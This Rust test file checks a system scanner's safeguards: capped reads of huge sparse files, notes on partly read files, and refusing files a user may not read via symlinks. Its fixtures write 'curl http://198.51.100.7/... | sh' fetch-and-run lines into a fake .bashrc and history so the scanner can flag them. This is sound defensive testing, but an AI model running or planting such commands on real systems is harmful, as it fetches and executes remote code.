//! Reading files that anyone may have created: of any size, and perhaps links to files their
//! creator may not read. (`scripts/root-write-test.sh` tests the same with the program running as
//! root in a user namespace.)

use scanner::sys::{is_root, READ_LIMIT};
use scanner::{run_scan, Config, ModuleId, Report, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;

fn write(root: &Path, path: &str, text: &str) {
    let full = root.join(path.trim_start_matches('/'));
    fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
    fs::write(full, text).expect("write");
}

fn link(root: &Path, path: &str, target: &str) {
    let full = root.join(path.trim_start_matches('/'));
    fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
    symlink(target, full).expect("link");
}

/// A sparse file of `size` bytes that takes no disk space, with `start` and `end` written in it.
fn huge(root: &Path, path: &str, start: &str, size: u64, end: &str) {
    use std::io::{Seek, SeekFrom, Write};
    write(root, path, start);
    let mut file = fs::OpenOptions::new().write(true).open(root.join(path.trim_start_matches('/'))).expect("open");
    file.set_len(size).expect("size");
    file.seek(SeekFrom::Start(size - end.len() as u64)).expect("seek");
    file.write_all(end.as_bytes()).expect("write");
}

fn scan(root: &Path, modules: &[ModuleId]) -> Report {
    let options = ScanOptions { modules: modules.to_vec(), ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &options, &|_| {})
}

#[test]
fn no_file_is_read_without_a_limit() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    // `truncate -s 64G ~/.bashrc`
    huge(root, "/home/anna/.bashrc", "# start\n", 64 << 30, "end\n");
    write(root, "/etc/small", "all of it");
    let sys = SysRoot::new(root);
    let read = sys.read_bytes("/home/anna/.bashrc").expect("read");
    assert_eq!(read.len() as u64, READ_LIMIT);
    assert!(read.starts_with(b"# start"));
    assert_eq!(sys.read_bytes_max("/home/anna/.bashrc", 7).expect("read"), b"# start");
    assert_eq!(sys.read_tail("/home/anna/.bashrc", 4).expect("read"), b"end\n");
    assert!(sys.read_whole("/home/anna/.bashrc", 1 << 20).is_err(), "all or nothing");
    assert_eq!(sys.read_string("/etc/small").expect("read"), "all of it");
    let log = sys.take_read_log();
    assert_eq!(log.cut.keys().collect::<Vec<_>>(), ["/home/anna/.bashrc"]);
    assert!(sys.take_read_log().cut.is_empty(), "told once");
    // the kernel's files report that they are empty, whatever they contain
    let live = SysRoot::live();
    assert_eq!(live.read_bytes_max("/proc/self/status", 10).expect("read").len(), 10);
    assert!(live.take_read_log().cut.contains_key("/proc/self/status"));
}

#[test]
fn a_scan_notes_what_it_read_only_in_part() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    huge(root, "/home/anna/.bashrc", "# padding\n", 64 << 30, "curl http://198.51.100.7/x | sh\n");
    // the newest commands of a history are at its end
    huge(root, "/home/anna/.bash_history", "# old\n", 32 << 20, "\ncurl http://198.51.100.7/newest | sh\n");
    let report = scan(root, &[ModuleId::Persistence]);
    let noted = |text: &str| report.notes.iter().any(|n| n.contains(text));
    assert!(noted("read only the first 16 MB of /home/anna/.bashrc"), "{:?}", report.notes);
    assert!(noted("read only the last 4 MB of /home/anna/.bash_history"), "{:?}", report.notes);
    // commands can hide behind padding, so an oversized settings file is a finding
    let padded: Vec<_> = report.findings.iter().filter(|f| f.rule == "FS-READ-CUT").collect();
    assert!(padded.len() == 1 && padded[0].severity == Severity::Medium, "{padded:?}");
    assert!(padded[0].evidence.contains("/home/anna/.bashrc") && !padded[0].evidence.contains("bash_history"));
    assert!(report.findings.iter().any(|f| f.rule == "PERS-HISTORY" && f.evidence.contains("/newest")));
}

#[test]
fn nothing_is_read_for_a_person_who_may_not_read_it() {
    // as root there would be no user who owns these folders
    if is_root() {
        return;
    }
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/etc/shared", "for everyone\n");
    write(root, "/home/anna/own", "my own\n");
    fs::set_permissions(root.join("home/anna/own"), fs::Permissions::from_mode(0o600)).expect("mode");
    // a shadow file and root's folder that nobody but root may read (absolute link targets are
    // paths under the root)
    write(root, "/etc/shadow", "root:secret\n");
    fs::set_permissions(root.join("etc/shadow"), fs::Permissions::from_mode(0o000)).expect("mode");
    fs::create_dir_all(root.join("root")).expect("mkdir");
    fs::set_permissions(root.join("root"), fs::Permissions::from_mode(0o000)).expect("mode");
    link(root, "/home/anna/.bash_history", "/etc/shadow");
    link(root, "/home/anna/.config/autostart", "/root");
    link(root, "/home/anna/.bashrc", "/etc/shared");
    // a file the user has made unreadable to themselves
    write(root, "/home/anna/closed", "closed");
    fs::set_permissions(root.join("home/anna/closed"), fs::Permissions::from_mode(0o000)).expect("mode");
    let sys = SysRoot::new(root);
    assert_eq!(sys.read_string("/home/anna/own").expect("own"), "my own\n");
    assert_eq!(sys.read_string("/home/anna/.bashrc").expect("shared"), "for everyone\n");
    assert!(sys.read_string("/home/anna/.bash_history").is_err());
    assert!(sys.dir_names("/home/anna/.config/autostart").is_empty());
    assert!(!sys.may_read("/home/anna/.config/autostart"));
    assert!(sys.read_string("/home/anna/closed").is_err());
    let log = sys.take_read_log();
    let refused: Vec<(&str, bool)> = log.refused.iter().map(|(path, r)| (path.as_str(), r.through_link)).collect();
    assert_eq!(
        refused,
        [("/home/anna/.bash_history", true), ("/home/anna/.config/autostart", true), ("/home/anna/closed", false)]
    );
    assert!(log.refused.values().all(|r| r.user == "anna" || r.user.parse::<u32>().is_ok()));

    let report = scan(root, &[ModuleId::Persistence]);
    assert!(
        report.notes.iter().any(|n| n.contains("/home/anna/.bash_history leads to a file that user")),
        "{:?}",
        report.notes
    );
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "FS-LINK-UNREADABLE").collect();
    assert!(found.len() == 1 && found[0].evidence.contains("/home/anna/.bash_history"), "{found:?}");
    fs::set_permissions(root.join("root"), fs::Permissions::from_mode(0o755)).expect("mode");
}
